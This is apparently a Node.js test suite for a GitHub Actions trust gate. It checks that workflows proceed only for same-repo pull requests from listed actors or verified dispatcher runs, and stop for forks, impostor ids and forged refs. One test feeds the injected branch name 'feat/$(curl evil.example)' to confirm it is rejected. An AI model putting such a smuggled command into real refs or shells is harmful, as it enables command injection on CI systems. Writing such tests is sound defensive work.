import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { afterEach, beforeEach, test } from "node:test";
import { fileURLToPath } from "node:url";

import { withRetry } from "../../scripts/pr-merge/enable-auto-merge.mjs";
import { readOutputs } from "../check-kill-switch/fixtures/read-outputs.mjs";
import { createRateLimitLatch, RateLimitStop } from "../log-api-budget/rate-guard.mjs";
import { commitPulls as readCommitPulls, createGitHub, GitHubError, readStore } from "../../scripts/lib/github-client.mjs";
import { appCloseKind, isTrustedClose } from "./close-trust.mjs";
import { listedChainEvents, loadTrustedActors, loadTrustedList, main, reconcilerRecordVouches } from "./check-trusted-trigger.mjs";
import { main as recordMain } from "./reconciler-record.mjs";
import { tempDir } from "../../../lib/test-tmp.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const FIXTURES = path.join(HERE, "fixtures");
const SCRIPT = path.join(HERE, "check-trusted-trigger.mjs");
const REPOSITORY = "melodic-software/claude-code-plugins";
const LIST = path.join(FIXTURES, "trusted-actors.json");
const HEAD_SHA = "1111111111111111111111111111111111111111";
const BASE_SHA = "2222222222222222222222222222222222222222";
const STRANGER = { login: "stranger", id: 9999001, type: "User" };
const OWN_RUN_ID = "39000000001";
const OWN_ROUTE = `GET /repos/${REPOSITORY}/actions/runs/${OWN_RUN_ID}`;
const USERS = {
  "kyle-sexton": { login: "kyle-sexton", id: 153232337, type: "User" },
  stranger: STRANGER,
  "claude[bot]": { login: "claude[bot]", id: 209825114, type: "Bot" },
  "melodic-automation-lanes[bot]": { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" },
  "github-actions[bot]": { login: "github-actions[bot]", id: 41898282, type: "Bot" },
  "github-merge-queue[bot]": { login: "github-merge-queue[bot]", id: 118344674, type: "Bot" },
};
const IMPOSTOR = { login: "kyle-sexton", id: 9999002, type: "User" };

const fixture = (name) => JSON.parse(readFileSync(path.join(FIXTURES, name), "utf8"));

const HEAD_REF_ROUTE = `GET /repos/${REPOSITORY}/git/ref/heads/feat/lane-probe`;
const HEAD_REF_AT = { ref: "refs/heads/feat/lane-probe", object: { sha: HEAD_SHA, type: "commit" } };

function fakeGitHub(routes) {
  const calls = [];
  const github = async (method, apiPath) => {
    calls.push(`${method} ${apiPath}`);
    const key = `${method} ${apiPath}`;
    if (key === HEAD_REF_ROUTE && !(key in routes)) {
      return structuredClone(HEAD_REF_AT);
    }
    if (!(key in routes)) {
      throw new GitHubError(404, key);
    }
    const value = typeof routes[key] === "function" ? routes[key]() : routes[key];
    if (value instanceof GitHubError) {
      throw value;
    }
    return structuredClone(value);
  };
  github.calls = calls;
  github.routes = routes;
  return github;
}

function inTurn(...values) {
  let read = 0;
  return () => values[Math.min(read++, values.length - 1)];
}

function fakeSleep() {
  const waits = [];
  const sleep = async (ms) => {
    waits.push(ms);
  };
  sleep.waits = waits;
  return sleep;
}

let dir;
beforeEach(() => {
  dir = tempDir("trusted-trigger-");
});
afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
});

function writeJson(name, value) {
  const file = path.join(dir, name);
  writeFileSync(file, typeof value === "string" ? value : JSON.stringify(value));
  return file;
}

async function gate({
  eventName,
  event,
  github = fakeGitHub({}),
  list = LIST,
  prNumber = "",
  deniedActorIds = "",
  triggeringActor = "kyle-sexton",
  dispatcherRunId,
  dispatcherWorkflow,
  runDispatcherWorkflow,
  runDispatcherUpstreams,
  runDispatcherRelay,
  expectedUpstreamHead,
  pushedCommit,
  lanesAppId,
  requirePr,
  runId = OWN_RUN_ID,
  dispatchedWorkflow,
  requireKind,
  appLabel,
  appFieldId,
  appFieldOption,
  appFieldName,
  appFieldOptionName,
  appFieldConfig,
  reconcilerWorkflow,
  ciStatusRerunWorkflow,
  runAttempt = "1",
  rerunner = USERS[triggeringActor.toLowerCase()],
  ownRun,
  sleep = fakeSleep(),
  attemptTimeoutMs,
  faultReason,
  botSenderIds,
  issueAuthor,
  chains,
}) {
  const outputPath = writeJson("output", "");
  const ownRoute = `GET /repos/${REPOSITORY}/actions/runs/${runId}`;
  const record = ownRun !== undefined ? ownRun : { id: Number(runId), run_attempt: Number(runAttempt), triggering_actor: rerunner };
  const withOwnRun = async (method, apiPath, ...rest) => {
    const key = `${method} ${apiPath}`;
    if (key !== ownRoute || key in (github.routes ?? {})) {
      return github(method, apiPath, ...rest);
    }
    github.calls?.push(key);
    if (record instanceof GitHubError) {
      throw record;
    }
    return structuredClone(record);
  };
  await main({
    env: {
      EVENT_NAME: eventName,
      EVENT_PATH: writeJson("event.json", event),
      TRUSTED_ACTORS_PATH: list,
      PR_NUMBER: prNumber,
      DENIED_ACTOR_IDS: deniedActorIds,
      TRIGGERING_ACTOR: triggeringActor,
      REPOSITORY,
      GITHUB_OUTPUT: outputPath,
      ...(dispatcherRunId === undefined ? {} : { DISPATCHER_RUN_ID: dispatcherRunId }),
      ...(dispatcherWorkflow === undefined ? {} : { DISPATCHER_WORKFLOW: dispatcherWorkflow }),
      ...(runDispatcherWorkflow === undefined
        ? {}
        : { RUN_DISPATCHER_WORKFLOW: runDispatcherWorkflow }),
      ...(runDispatcherUpstreams === undefined
        ? {}
        : { RUN_DISPATCHER_UPSTREAMS: runDispatcherUpstreams }),
      ...(runDispatcherRelay === undefined ? {} : { RUN_DISPATCHER_RELAY: runDispatcherRelay }),
      ...(expectedUpstreamHead === undefined ? {} : { EXPECTED_UPSTREAM_HEAD: expectedUpstreamHead }),
      ...(pushedCommit === undefined ? {} : { PUSHED_COMMIT: pushedCommit }),
      ...(lanesAppId === undefined ? {} : { LANES_APP_ID: lanesAppId }),
      ...(requirePr === undefined ? {} : { REQUIRE_PR: requirePr }),
      ...(runId === undefined ? {} : { GITHUB_RUN_ID: runId }),
      ...(dispatchedWorkflow === undefined ? {} : { DISPATCHED_WORKFLOW: dispatchedWorkflow }),
      ...(requireKind === undefined ? {} : { REQUIRE_KIND: requireKind }),
      ...(appLabel === undefined ? {} : { APP_LABEL: appLabel }),
      ...(appFieldId === undefined ? {} : { APP_FIELD_ID: appFieldId }),
      ...(appFieldOption === undefined ? {} : { APP_FIELD_OPTION: appFieldOption }),
      ...(appFieldName === undefined ? {} : { APP_FIELD_NAME: appFieldName }),
      ...(appFieldOptionName === undefined ? {} : { APP_FIELD_OPTION_NAME: appFieldOptionName }),
      ...(appFieldConfig === undefined ? {} : { APP_FIELD_CONFIG: appFieldConfig }),
      ...(reconcilerWorkflow === undefined ? {} : { RECONCILER_WORKFLOW: reconcilerWorkflow }),
      ...(ciStatusRerunWorkflow === undefined ? {} : { CI_STATUS_RERUN_WORKFLOW: ciStatusRerunWorkflow }),
      ...(runAttempt === undefined ? {} : { GITHUB_RUN_ATTEMPT: runAttempt }),
      ...(faultReason === undefined ? {} : { FAULT_REASON: faultReason }),
      ...(botSenderIds === undefined ? {} : { BOT_SENDER_IDS: botSenderIds }),
      ...(issueAuthor === undefined ? {} : { ISSUE_AUTHOR: issueAuthor }),
    },
    github: withOwnRun,
    sleep,
    attemptTimeoutMs,
    ...(chains === undefined ? {} : { chains }),
  });
  return readOutputs(readFileSync(outputPath, "utf8"));
}

const STOPPED = (reason) => ({
  proceed: "false",
  reason,
  "pr-number": "",
  "head-ref": "",
  "head-sha": "",
  "base-sha": "",
  "pr-base-sha": "",
});
const PROCEED = {
  proceed: "true",
  reason: "ok",
  "pr-number": "42",
  "head-ref": "feat/lane-probe",
  "head-sha": HEAD_SHA,
  "base-sha": BASE_SHA,
  "pr-base-sha": BASE_SHA,
};

test("pull_request: same-repo PR from a listed author and actor proceeds", async () => {
  assert.deepEqual(
    await gate({ eventName: "pull_request", event: fixture("event-pull-request.json") }),
    PROCEED,
  );
});

test("pull_request: a fork PR stops with fork", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.repo.full_name = "stranger/claude-code-plugins";
  event.pull_request.head.repo.fork = true;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("fork"));
});

test("pull_request: a null head repo counts as a fork", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.repo = null;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("fork"));
});

test("pull_request: an unlisted actor stops with untrusted-actor", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-actor"));
});

test("pull_request: an unlisted PR author stops with untrusted-author", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.user = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-author"));
});

test("pull_request: a listed login under a different id is not trusted", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = { login: "kyle-sexton", id: 123, type: "User" };
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-actor"));
});

test("pull_request: a head ref with shell syntax stops with no-pr", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.ref = "feat/$(curl evil.example)";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("no-pr"));
});

test("pull_request: a renamed login keeps trust through its listed id", async () => {
  const event = fixture("event-pull-request.json");
  event.sender.login = "kyle-renamed";
  event.pull_request.user.login = "kyle-renamed";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("workflow_dispatch: resolves the head ref of a same-repo PR by fetching it", async () => {
  const github = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
  });
  const outputs = await gate({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    github,
    prNumber: "42",
  });
  assert.deepEqual(outputs, PROCEED);
  assert.deepEqual(github.calls, [`GET /repos/${REPOSITORY}/pulls/42`, HEAD_REF_ROUTE, OWN_ROUTE]);
});

test("workflow_dispatch: a fetched PR with a null head repo counts as a fork", async () => {
  const pull = fixture("api-pull-42.json");
  pull.head.repo = null;
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
    }),
    STOPPED("fork"),
  );
});

test("workflow_dispatch: a fork PR stops with fork without reading its branch or waiting", async () => {
  const pull = fixture("api-pull-42.json");
  pull.head.repo = { id: 2, full_name: "stranger/claude-code-plugins", fork: true };
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  const sleep = fakeSleep();
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
      sleep,
    }),
    STOPPED("fork"),
  );
  assert.deepEqual(github.calls, [`GET /repos/${REPOSITORY}/pulls/42`]);
  assert.deepEqual(sleep.waits, []);
});

test("workflow_dispatch: no PR number stops with no-pr", async () => {
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json") }),
    STOPPED("no-pr"),
  );
});

test("workflow_dispatch: a PR number that is not a positive integer stops before any request", async () => {
  const github = fakeGitHub({});
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42/../../user",
    }),
    STOPPED("no-pr"),
  );
  assert.deepEqual(github.calls, []);
});

test("workflow_dispatch: a PR that cannot be fetched stops with no-pr", async () => {
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      prNumber: "42",
    }),
    STOPPED("no-pr"),
  );
});

test("workflow_dispatch: an unlisted dispatcher stops with untrusted-actor", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.sender = STRANGER;
  const github = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }),
    STOPPED("untrusted-actor"),
  );
});

const commitPulls = `GET /repos/${REPOSITORY}/commits/${HEAD_SHA}/pulls?per_page=100&page=1`;

test("workflow_run: empty pull_requests still resolves a same-repo PR by fetching", async () => {
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    PROCEED,
  );
});

const GRAPHQL_PULL_42 = {
  number: 42,
  state: "OPEN",
  isDraft: false,
  headRefName: "feat/lane-probe",
  headRefOid: HEAD_SHA,
  baseRefName: "main",
  baseRefOid: "2222222222222222222222222222222222222222",
  headRepository: { nameWithOwner: REPOSITORY },
  author: { __typename: "User", login: "kyle-sexton", databaseId: 153232337 },
  labels: { nodes: [], pageInfo: { hasNextPage: false } },
};
const associated = (...nodes) => ({
  data: { repository: { object: { associatedPullRequests: { nodes, pageInfo: { hasNextPage: false } } } } },
});

test("workflow_run: a commit pulls read that fails falls back to the commit's GraphQL pull requests", async () => {
  const github = fakeGitHub({
    [commitPulls]: new GitHubError(500, commitPulls),
    "POST /graphql": associated(GRAPHQL_PULL_42, { ...GRAPHQL_PULL_42, number: 7, state: "MERGED" }),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    PROCEED,
  );
  assert.deepEqual(github.calls.slice(0, 2), [commitPulls, "POST /graphql"]);
});

test("workflow_run: a GraphQL fallback with no open pull request stops with no-pr", async () => {
  const github = fakeGitHub({
    [commitPulls]: new GitHubError(500, commitPulls),
    "POST /graphql": associated({ ...GRAPHQL_PULL_42, state: "CLOSED" }),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: a hung GraphQL fallback is aborted at the attempt timeout and stops with no-pr", { timeout: 5000 }, async () => {
  const base = fakeGitHub({ [commitPulls]: new GitHubError(500, commitPulls) });
  const github = async (method, apiPath, body, headers, options) => {
    if (method !== "POST" || apiPath !== "/graphql") {
      return base(method, apiPath, body, headers);
    }
    base.calls.push(`${method} ${apiPath}`);
    return new Promise((_, reject) => options?.signal?.addEventListener("abort", () => reject(options.signal.reason)));
  };
  github.calls = base.calls;
  github.routes = base.routes;
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github, attemptTimeoutMs: 5 }),
    STOPPED("no-pr"),
  );
  assert.deepEqual(base.calls.slice(0, 2), [commitPulls, "POST /graphql"]);
});

test("workflow_run: a fork head_repository stops with fork before any request", async () => {
  const event = fixture("event-workflow-run.json");
  event.workflow_run.head_repository.full_name = "stranger/claude-code-plugins";
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("fork"));
  assert.deepEqual(github.calls, []);
});

test("workflow_run: a run with no associated open PR stops with no-pr", async () => {
  const github = fakeGitHub({ [commitPulls]: [] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: a PR whose head moved past the run's SHA stops with no-pr", async () => {
  const moved = fixture("api-pull-42.json");
  moved.head.sha = "3333333333333333333333333333333333333333";
  const github = fakeGitHub({ [commitPulls]: [moved] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: two open same-repo PRs on the SHA are ambiguous and stop with no-pr", async () => {
  const second = fixture("api-pull-42.json");
  second.number = 43;
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json"), second] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: an unlisted actor of the failed run stops with untrusted-actor", async () => {
  const event = fixture("event-workflow-run.json");
  event.workflow_run.triggering_actor = STRANGER;
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event, github }),
    STOPPED("untrusted-actor"),
  );
});

test("pull_request: a PR stacked on a non-default branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  event.pull_request.base.ref = "feat/stack-parent";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a PR into a default branch not named main proceeds", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "trunk";
  event.pull_request.base.ref = "trunk";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("pull_request: a payload with no default branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  delete event.repository.default_branch;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("workflow_dispatch: a fetched PR on a non-default base stops with untrusted-base", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const pull = fixture("api-pull-42.json");
  pull.base.ref = "feat/stack-parent";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }),
    STOPPED("untrusted-base"),
  );
});

test("workflow_run: a PR on a non-default base stops with untrusted-base", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const pull = fixture("api-pull-42.json");
  pull.base.ref = "feat/stack-parent";
  const github = fakeGitHub({ [commitPulls]: [pull] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("untrusted-base"));
});

const STACK_BASE_SHA = "3333333333333333333333333333333333333333";
const asLayer = (pull, stackBase = "main") => {
  pull.base.ref = "feat/stack-parent";
  pull.stack = { id: 1, number: 7, position: 2, size: 2, base: { ref: stackBase, sha: STACK_BASE_SHA } };
  return pull;
};
const LAYER_PROCEED = { ...PROCEED, "base-sha": STACK_BASE_SHA, "pr-base-sha": BASE_SHA };

test("pull_request: a stack layer whose stack targets the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request);
  assert.deepEqual(await gate({ eventName: "pull_request", event }), LAYER_PROCEED);
});

test("pull_request: a stack layer whose stack targets another branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request, "release/x");
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a stack layer whose stack base SHA is malformed stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request).stack.base.sha = "main";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a PR into the default branch keeps its own base SHA when it is a stack's bottom layer", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  event.pull_request.base.ref = "main";
  event.pull_request.stack = { id: 1, number: 7, position: 1, size: 2, base: { ref: "main", sha: STACK_BASE_SHA } };
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("workflow_dispatch: a fetched stack layer on the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: asLayer(fixture("api-pull-42.json")) });
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }), LAYER_PROCEED);
});

test("workflow_dispatch: a fetched stack layer on another branch stops with untrusted-base", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: asLayer(fixture("api-pull-42.json"), "release/x") });
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }), STOPPED("untrusted-base"));
});

test("workflow_run: a stack layer on the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [commitPulls]: [asLayer(fixture("api-pull-42.json"))] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), LAYER_PROCEED);
});

test("workflow_run: a stack layer on another branch stops with untrusted-base", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [commitPulls]: [asLayer(fixture("api-pull-42.json"), "release/x")] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("untrusted-base"));
});

const DISPATCHER_RUN_ID = "38155572048";
const SELF_RUN_ID = "38155580529";
const DISPATCHER_WORKFLOW = ".github/workflows/pr-unblock-dispatch.yml";
const DISPATCHER_HEAD = "4444444444444444444444444444444444444444";
const pullRoute = `GET /repos/${REPOSITORY}/pulls/42`;
const dispatcherRoute = `GET /repos/${REPOSITORY}/actions/runs/${DISPATCHER_RUN_ID}`;
const selfRoute = `GET /repos/${REPOSITORY}/actions/runs/${SELF_RUN_ID}`;
const DISPATCHED_WORKFLOW = ".github/workflows/pr-unblock-fix-ci.yml";
const TIP_SHA = "5555555555555555555555555555555555555555";
const tipRoute = `GET /repos/${REPOSITORY}/git/ref/heads/main`;
const tagRoute = `GET /repos/${REPOSITORY}/git/ref/tags/main`;
const compareRoute = `GET /repos/${REPOSITORY}/compare/${DISPATCHER_HEAD}...${TIP_SHA}`;
const ACTIONS_BOT = { login: "github-actions[bot]", id: 41898282, type: "Bot" };
const KYLE = { login: "kyle-sexton", id: 153232337, type: "User" };
const TIP_REF = { ref: "refs/heads/main", object: { sha: TIP_SHA, type: "commit" } };

const artifactsRoute = `${dispatcherRoute}/artifacts?per_page=100`;
const RECORD = fixture("api-run-dispatcher-artifacts.json").artifacts[0];
const listing = (...artifacts) => ({ total_count: artifacts.length, artifacts });
const record = (overrides = {}) => ({ ...RECORD, ...overrides });

function dispatcherRoutes({
  dispatcher = {},
  self = {},
  compare = { status: "ahead" },
  tip = TIP_REF,
  artifacts = listing(record()),
} = {}) {
  return {
    [pullRoute]: fixture("api-pull-42.json"),
    [dispatcherRoute]:
      typeof dispatcher === "function"
        ? dispatcher
        : { ...fixture("api-run-dispatcher.json"), ...dispatcher },
    [selfRoute]: { ...fixture("api-run-self.json"), ...self },
    [tipRoute]: tip,
    [compareRoute]: compare,
    [artifactsRoute]: artifacts,
  };
}

const dispatcherIn = (...statuses) =>
  inTurn(...statuses.map((status) => ({ ...fixture("api-run-dispatcher.json"), status })));

function dispatched({ github, event = fixture("event-workflow-dispatch-dispatcher.json"), ...rest }) {
  return gate({
    eventName: "workflow_dispatch",
    event,
    github,
    prNumber: "42",
    triggeringActor: "github-actions[bot]",
    dispatcherRunId: DISPATCHER_RUN_ID,
    dispatcherWorkflow: DISPATCHER_WORKFLOW,
    dispatchedWorkflow: DISPATCHED_WORKFLOW,
    runId: SELF_RUN_ID,
    ...rest,
  });
}

test("dispatcher: a run created inside a push dispatcher run's window proceeds", async () => {
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github }), PROCEED);
  assert.deepEqual(
    [...github.calls].sort(),
    [
      artifactsRoute,
      compareRoute,
      dispatcherRoute,
      dispatcherRoute,
      pullRoute,
      HEAD_REF_ROUTE,
      selfRoute,
      tagRoute,
      tipRoute,
    ].sort(),
  );
});

test("dispatcher: the window closes ten minutes after the dispatcher run started", async () => {
  const long = { updated_at: "2026-10-11T12:30:00Z" };
  const edge = fakeGitHub(
    dispatcherRoutes({ dispatcher: long, self: { created_at: "2026-10-11T12:10:05Z" } }),
  );
  assert.deepEqual(await dispatched({ github: edge }), PROCEED);
  const late = fakeGitHub(
    dispatcherRoutes({ dispatcher: long, self: { created_at: "2026-10-11T12:10:06Z" } }),
  );
  assert.deepEqual(await dispatched({ github: late }), STOPPED("untrusted-actor"));
});

for (const [label, overrides] of [
  ["this run's path is another workflow", { self: { path: ".github/workflows/pr-refine.yml" } }],
  ["this run's event is not workflow_dispatch", { self: { event: "push" } }],
  ["the tip ref resolves to another ref", {
    tip: { ...TIP_REF, ref: "refs/heads/main-old" },
  }],
]) {
  test(`dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(dispatcherRoutes(overrides));
    assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  });
}

test("dispatcher: an empty dispatched-workflow stops even against a run with an empty path", async () => {
  const github = fakeGitHub(dispatcherRoutes({ self: { path: "" } }));
  assert.deepEqual(
    await dispatched({ github, dispatchedWorkflow: "" }),
    STOPPED("untrusted-actor"),
  );
});

test("dispatcher: a tag sharing the default branch name stops with untrusted-actor", async () => {
  const github = fakeGitHub({
    ...dispatcherRoutes(),
    [tagRoute]: { ref: "refs/tags/main", object: { sha: DISPATCHER_HEAD, type: "commit" } },
  });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
});

test("dispatcher: a tag lookup that fails other than 404 stops with untrusted-actor", async () => {
  const github = fakeGitHub({ ...dispatcherRoutes(), [tagRoute]: new GitHubError(500, "tag") });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
});

test("dispatcher: a tip ref without a commit SHA stops before the compare", async () => {
  const github = fakeGitHub({
    ...dispatcherRoutes({ tip: { ...TIP_REF, object: { sha: "main" } } }),
    [`GET /repos/${REPOSITORY}/compare/${DISPATCHER_HEAD}...main`]: { status: "ahead" },
  });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.some((call) => call.includes("/compare/")));
});

test("dispatcher: a failed tip ref read stops with untrusted-actor", async () => {
  const all = dispatcherRoutes();
  delete all[tipRoute];
  assert.deepEqual(await dispatched({ github: fakeGitHub(all) }), STOPPED("untrusted-actor"));
});

for (const [label, ref] of [
  ["a tag ref", "refs/tags/main"],
  ["another branch", "refs/heads/feat/x"],
  ["no ref", undefined],
]) {
  test(`dispatcher: this run dispatched on ${label} stops with untrusted-actor`, async () => {
    const event = fixture("event-workflow-dispatch-dispatcher.json");
    if (ref === undefined) {
      delete event.ref;
    } else {
      event.ref = ref;
    }
    const github = fakeGitHub(dispatcherRoutes());
    assert.deepEqual(await dispatched({ github, event }), STOPPED("untrusted-actor"));
  });
}

test("dispatcher: a dispatcher run that has since completed still proceeds", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: { status: "completed", conclusion: "success" } }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

test("dispatcher: a run that queued past the window before the gate proceeds on its created_at", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({
      self: { run_started_at: "2026-10-11T13:30:00Z", updated_at: "2026-10-11T13:30:00Z" },
    }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

test("dispatcher: created_at on either edge of the window proceeds", async () => {
  for (const created of ["2026-10-11T12:00:05Z", "2026-10-11T12:05:00Z"]) {
    const github = fakeGitHub(dispatcherRoutes({ self: { created_at: created } }));
    assert.deepEqual(await dispatched({ github }), PROCEED, created);
  }
});

test("dispatcher: compare status identical (the dispatcher ran on the tip) proceeds", async () => {
  const github = fakeGitHub(dispatcherRoutes({ compare: { status: "identical" } }));
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

test("dispatcher: a dispatcher run a listed human dispatched proceeds", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: { event: "workflow_dispatch", actor: KYLE, triggering_actor: KYLE },
    }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

test("dispatcher: a scheduled dispatcher run on the default branch proceeds", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: { event: "schedule", actor: STRANGER, triggering_actor: STRANGER },
    }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

for (const [label, overrides] of [
  ["created before the dispatcher run started", { self: { created_at: "2026-10-11T12:00:04Z" } }],
  ["created after the dispatcher run's updated_at", { self: { created_at: "2026-10-11T12:05:01Z" } }],
  ["the run's path is another workflow", { dispatcher: { path: ".github/workflows/ci.yml" } }],
  ["the run's path names the workflow at another ref", {
    dispatcher: { path: `${DISPATCHER_WORKFLOW}@refs/heads/feat/x` },
  }],
  ["the run's branch is not the default branch", { dispatcher: { head_branch: "feat/forged" } }],
  ["the run's event is schedule on another branch", {
    dispatcher: { event: "schedule", head_branch: "feat/forged" },
  }],
  ["the run's event is schedule from another workflow", {
    dispatcher: { event: "schedule", path: ".github/workflows/ci.yml" },
  }],
  ["the run's event is pull_request, even with a listed human actor", {
    dispatcher: { event: "pull_request", actor: KYLE, triggering_actor: KYLE },
  }],
  ["an unlisted user dispatched the dispatcher run", {
    dispatcher: { event: "workflow_dispatch", actor: STRANGER, triggering_actor: STRANGER },
  }],
  ["github-actions[bot] dispatched the dispatcher run", {
    dispatcher: { event: "workflow_dispatch", actor: ACTIONS_BOT, triggering_actor: ACTIONS_BOT },
  }],
  ["the run's head_sha is not an ancestor of the tip (diverged)", { compare: { status: "diverged" } }],
  ["the run's head_sha is ahead of the tip (behind)", { compare: { status: "behind" } }],
  ["the run belongs to another repository", {
    dispatcher: { repository: { id: 2, full_name: "stranger/claude-code-plugins" } },
  }],
  ["the run_attempt > 1 re-run was triggered by an unlisted user", {
    dispatcher: { run_attempt: 2, triggering_actor: STRANGER },
  }],
  ["the run_attempt > 1 re-run was triggered by a listed bot, not a human", {
    dispatcher: {
      run_attempt: 2,
      triggering_actor: { login: "claude[bot]", id: 209825114, type: "Bot" },
    },
  }],
  ["the run_attempt > 1 re-run has no triggering_actor", {
    dispatcher: { run_attempt: 2, triggering_actor: null },
  }],
